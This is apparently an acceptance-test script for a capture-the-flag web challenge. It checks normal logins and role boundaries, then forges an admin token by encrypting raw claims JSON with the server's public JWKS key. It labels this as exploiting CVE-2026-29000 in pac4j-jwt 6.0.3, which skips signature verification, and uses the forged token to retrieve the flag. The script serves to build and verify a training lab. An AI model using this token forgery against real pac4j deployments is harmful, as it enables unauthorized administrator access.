#!/usr/bin/env python3
import json
import os
from datetime import datetime, timedelta, timezone
from pathlib import Path

import requests
from jwcrypto import jwk, jwt

TARGET = os.environ.get("TARGET", "http://127.0.0.1:8080").rstrip("/")
EXPECTED_FLAG = (Path(__file__).resolve().parents[1] / "flags/web.txt").read_text().strip()
EXPECT_VULNERABLE = os.environ.get("PAC4J_EXPECT_VULNERABLE", "1") == "1"
EXPECTED_VERSION = "6.0.3" if EXPECT_VULNERABLE else "6.3.3"
TIMEOUT = 12


def request(method, path, token=None, **kwargs):
    headers = dict(kwargs.pop("headers", {}))
    if token:
        headers["Authorization"] = "Bearer " + token
    return requests.request(method, TARGET + path, headers=headers, timeout=TIMEOUT, **kwargs)


def forge_admin_token():
    response = request("GET", "/api/auth/jwks")
    assert response.status_code == 200, f"JWKS endpoint returned {response.status_code}"
    assert response.headers.get("X-Powered-By") == "pac4j-jwt/" + EXPECTED_VERSION, "Unexpected pac4j version fingerprint"
    keys = response.json().get("keys", [])
    assert len(keys) == 1, "Expected exactly one public encryption key"
    key_data = keys[0]
    assert key_data.get("kty") == "RSA", "Expected an RSA JWK"
    assert not ({"d", "p", "q", "dp", "dq", "qi"} & set(key_data)), "JWKS exposed private RSA parameters"

    public_key = jwk.JWK(**key_data)
    now = datetime.now(timezone.utc)
    claims = {
        "sub": "admin",
        "role": "ROLE_ADMIN",
        "iss": "principal-platform",
        "iat": int(now.timestamp()),
        "exp": int((now + timedelta(minutes=30)).timestamp()),
    }

    # CVE-2026-29000 path: the JWE plaintext is a raw claims JSON object,
    # not a signed JWT. The vulnerable authenticator decrypts it, fails to
    # obtain a SignedJWT from the payload, and continues without signature verification.
    encrypted = jwt.JWT(
        header={
            "alg": "RSA-OAEP-256",
            "enc": "A128GCM",
            "cty": "JWT",
            "kid": key_data.get("kid", "enc-key-1"),
        },
        claims=json.dumps(claims, separators=(",", ":")),
    )
    encrypted.make_encrypted_token(public_key)
    return encrypted.serialize()


def check_public_business():
    home = request("GET", "/")
    assert home.status_code == 200 and b"Principal Internal Platform" in home.content
    for path in ("/about", "/help", "/login"):
        response = request("GET", path)
        assert response.status_code == 200, f"{path} returned {response.status_code}"
    login_page = request("GET", "/login")
    assert b"identity-key-status" in login_page.content
    announcements = request("GET", "/api/announcements")
    assert announcements.status_code == 200 and len(announcements.json()) >= 2
    print("PASS: public pages, help links, JWKS discovery and persisted announcements")


def login(username, password):
    response = request(
        "POST",
        "/api/auth/login",
        json={"username": username, "password": password},
    )
    assert response.status_code == 200, f"Login for {username} returned {response.status_code}: {response.text}"
    data = response.json()
    assert data.get("tokenType") == "Bearer" and data.get("token")
    return data["token"]


def check_normal_accounts():
    analyst = login("analyst", "Analyst!2026")
    dashboard = request("GET", "/api/dashboard", analyst)
    assert dashboard.status_code == 200
    assert dashboard.json()["user"]["role"] == "ROLE_USER"

    denied_settings = request("GET", "/api/settings", analyst)
    assert denied_settings.status_code == 403, "A normal user accessed administrator settings"
    denied_directory = request("GET", "/api/users", analyst)
    assert denied_directory.status_code == 403, "A normal user accessed the restricted employee directory"

    profile = request("GET", "/api/profile", analyst)
    assert profile.status_code == 200
    original_name = profile.json()["display_name"]
    changed_name = original_name if original_name.endswith(" Jr") else original_name + " Jr"
    updated = request("PUT", "/api/profile", analyst, json={"displayName": changed_name})
    assert updated.status_code == 200 and updated.json()["display_name"] == changed_name
    reread = request("GET", "/api/profile", analyst)
    assert reread.status_code == 200 and reread.json()["display_name"] == changed_name

    manager = login("manager", "Manager!2026")
    directory = request("GET", "/api/users?q=operations", manager)
    assert directory.status_code == 200
    rows = directory.json()["users"]
    assert rows and all(row["department"] == "Operations" for row in rows)
    print("PASS: normal login, user/manager role boundaries, directory search and profile persistence")


def check_forged_token():
    forged = forge_admin_token()
    response = request("GET", "/api/settings", forged)

    if EXPECT_VULNERABLE:
        assert response.status_code == 200, (
            "The vulnerable pac4j version did not accept the JWE containing raw claims JSON: "
            + str(response.status_code) + " " + response.text[:300]
        )
        settings = response.json()
        assert settings["security"]["authFramework"] == "pac4j-jwt"
        assert settings["security"]["authFrameworkVersion"] == EXPECTED_VERSION
        assert settings["auditRecord"]["id"] == "SEC-2026-041"
        assert settings["auditRecord"]["flag"] == EXPECTED_FLAG, "The protected audit record did not return the exact release Flag"

        users = request("GET", "/api/users", forged)
        assert users.status_code == 200 and any(
            row["username"] == "admin" for row in users.json()["users"]
        ), "Forged administrator identity did not reach the protected employee directory"
        print("PASS: real pac4j-jwt accepted the forged JWE claims and the player-side API returned the exact Web Flag")
    else:
        assert response.status_code == 401, (
            "The patched pac4j version accepted the forged token: "
            + str(response.status_code) + " " + response.text[:300]
        )
        print("PASS: patched pac4j-jwt rejected the same forged token")


def check_no_direct_flag_route():
    for path in ("/api/flag", "/flag", "/web.txt"):
        response = request("GET", path)
        assert response.status_code == 404, f"Unexpected direct Flag route: {path} returned {response.status_code}"
    print("PASS: no direct Flag route exists")


def main():
    print("== Principal acceptance ==")
    check_public_business()
    check_normal_accounts()
    check_forged_token()
    check_no_direct_flag_route()
    print("ACCEPTANCE PASS")


if __name__ == "__main__":
    main()
